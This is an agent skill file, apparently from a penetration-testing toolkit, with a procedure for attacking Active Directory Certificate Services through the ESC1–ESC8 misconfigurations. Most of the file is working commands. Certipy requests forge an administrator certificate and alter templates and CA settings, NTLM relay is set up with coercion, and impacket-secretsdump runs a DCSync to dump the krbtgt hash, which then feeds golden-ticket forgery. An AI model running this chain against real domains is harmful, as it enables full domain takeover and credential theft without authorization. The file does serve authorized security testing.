---
name: adcs-attacks
description: ADCS attacks: ESC1-8, certificate template abuse, relay
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [windows, active-directory]
tags: [adcs, esc1-8, kerberos, certificates, relay, privilege-escalation]
related_skills: [infra-pentest, kerberos-attacks, password-attacks]
---

# ADCS Attacks

## When to Use
- Active Directory engagements where a Certificate Authority exists (nearly every domain).
- Escalating from a low-privileged domain account to DA via template misconfiguration.
- Pivoting after obtaining a machine or user cert/hash (pass-the-cert, shadow credentials).
- Use with: `infra-pentest` (network foothold), `kerberos-attacks` (DCSync post-forgery).

## Procedure

1. **Enumerate CAs and templates.**
   `certipy find -u user@dc.local -p 'Pass' -dc-ip 10.0.0.1 -stdout`
   Also: `certutil -TCAInfo` on an authed host, and PSPKIAudit on the CA for deep config review.
   *Check:* Output lists CA name, web enrollment endpoints, and every template with its flags, enrollment principals, and EKUs. Record CA hostname, CA name, and template names.

2. **Hunt ESC1 — template allows attacker-supplied SAN.**
   Grep certipy output for `ENROLLEE_SUPPLIES_SUBJECT` (or `msPKI-Certificate-Name-Flag: 0x1`) combined with `Client Authentication` EKU and your user/group in enrollment rights. Then:
   `certipy req -u user@dc.local -p 'Pass' -ca CA-NAME -template VulnTemplate -upn administrator@dc.local`
   *Check:* Issued `.pfx` file saved and the certificate's UPN is administrator.

3. **Hunt ESC2/ESC3 — over-privileged EKUs.**
   Templates with `Any Purpose` or `Certificate Request Agent` EKU. ESC3: enroll in the agent template, then request a cert on behalf of a DA:
   `certipy req -template AgentTemplate -pfx agent.pfx ... -on-behalf-of 'dc\\administrator'`
   *Check:* Agent pfx issued, then on-behalf pfx issued for the target principal.

4. **Hunt ESC4/ESC6/ESC7 — write and CA-level abuse.**
   ESC4: template grants you `WriteDacl`/`WriteOwner` (certipy flags it) — modify it into an ESC1 template, then enroll. ESC6: `certipy ca -ca CA -update-config EnrollDisposition` / check `EDITF_ATTRIBUTESUBJECTALTNAME2` flag and abuse with any template. ESC7: you hold `ManageCA`/`ManageCertificates` — grant yourself enrollment or approve pending requests: `certipy ca -ca CA -enable-template VulnTemplate`.
   *Check:* Template/CA mutation succeeds and enrollment under the modified state issues a usable pfx.

5. **Hunt ESC8 — NTLM relay to web enrollment.**
   Confirm `http://ca-host/certsrv` allows NTLM (no EPA). Run coercion (PetitPotam/Printerbug) into `certipy relay`:
   `certipy relay -ca CA-NAME` then `coercer`/PetitPotam against the DC if targeting machine auth for a DC cert.
   *Check:* Relay captures the authentication and issues a `.pfx`; if DC machine cert, proceed to step 6.

6. **Escalate — pass-the-cert / shadow credentials to DCSync.**
   `certipy auth -pfx admin.pfx -dc-ip 10.0.0.1` → yields NT hash (or shadow-credential chain: `pywhisker.py add` msDS-KeyCredentialLink → PKINIT). Use hash for DCSync: `impacket-secretsdump dc.local/administrator@10.0.0.1 -hashes :<nt>`.
   *Check:* DCSync dumps the `krbtgt` hash.

## Pitfalls
- Enrollment rights sit at the bottom of the certipy output — don't scan only template flags; check `Enrollment Rights`/`Certificate Principals` groups.
- Certipy versions differ on flag names and JSON layout — read the version's own output, not cached notes.
- ESC6 fixes (EPA required, `EDITF` removed) are common on patched CAs; verify the flag is actually present on the live CA, not assumed.
- `certipy auth` against a UPN-cert of an account with Kerberos pre-auth disabled fails — pass `-no-hash`/use PKINIT paths instead of retrying blindly.
- DC machine certs from ESC8 must request the right CA template (e.g. `DomainController`-compatible); a user-template cert won't PKINIT as the DC.
- Relaying requires SMB signing not enforced on the target; verify before burning time on a dead relay.

## Verification (MANDATORY)
- Fresh reproduce: on a clean session, re-run the enumeration command and confirm the vulnerable template/CA setting is still present, then re-request the certificate end-to-end.
- Negative control: run the same enrollment as a principal NOT in enrollment rights — it must fail with access denied. If it succeeds, the rights parsing was wrong.
- Within 60s of claim, artifact check: the `.pfx` exists on disk, `certipy auth -pfx ...` prints an NT hash, and `secretsdump` output includes `administrator:500:aad3b...:<nt>`.
- Verdict: CONFIRMED if forged-cert authentication plus DCSync reproduced against the live DC this session; REJECTED otherwise. Delete all pfx files, dumped hashes, and any modified template/CA config (revert ESC4 changes explicitly) immediately after verdict.

## Handoff
- Dumped NTLM hashes and DCSync results → `password-attacks` (cracking), `kerberos-attacks` (golden ticket with krbtgt hash).
- ESC8 relay chains feed `network-pivot` (positioning/coercion from an adjacent network) and `infra-pentest` (broader host testing on the CA server).
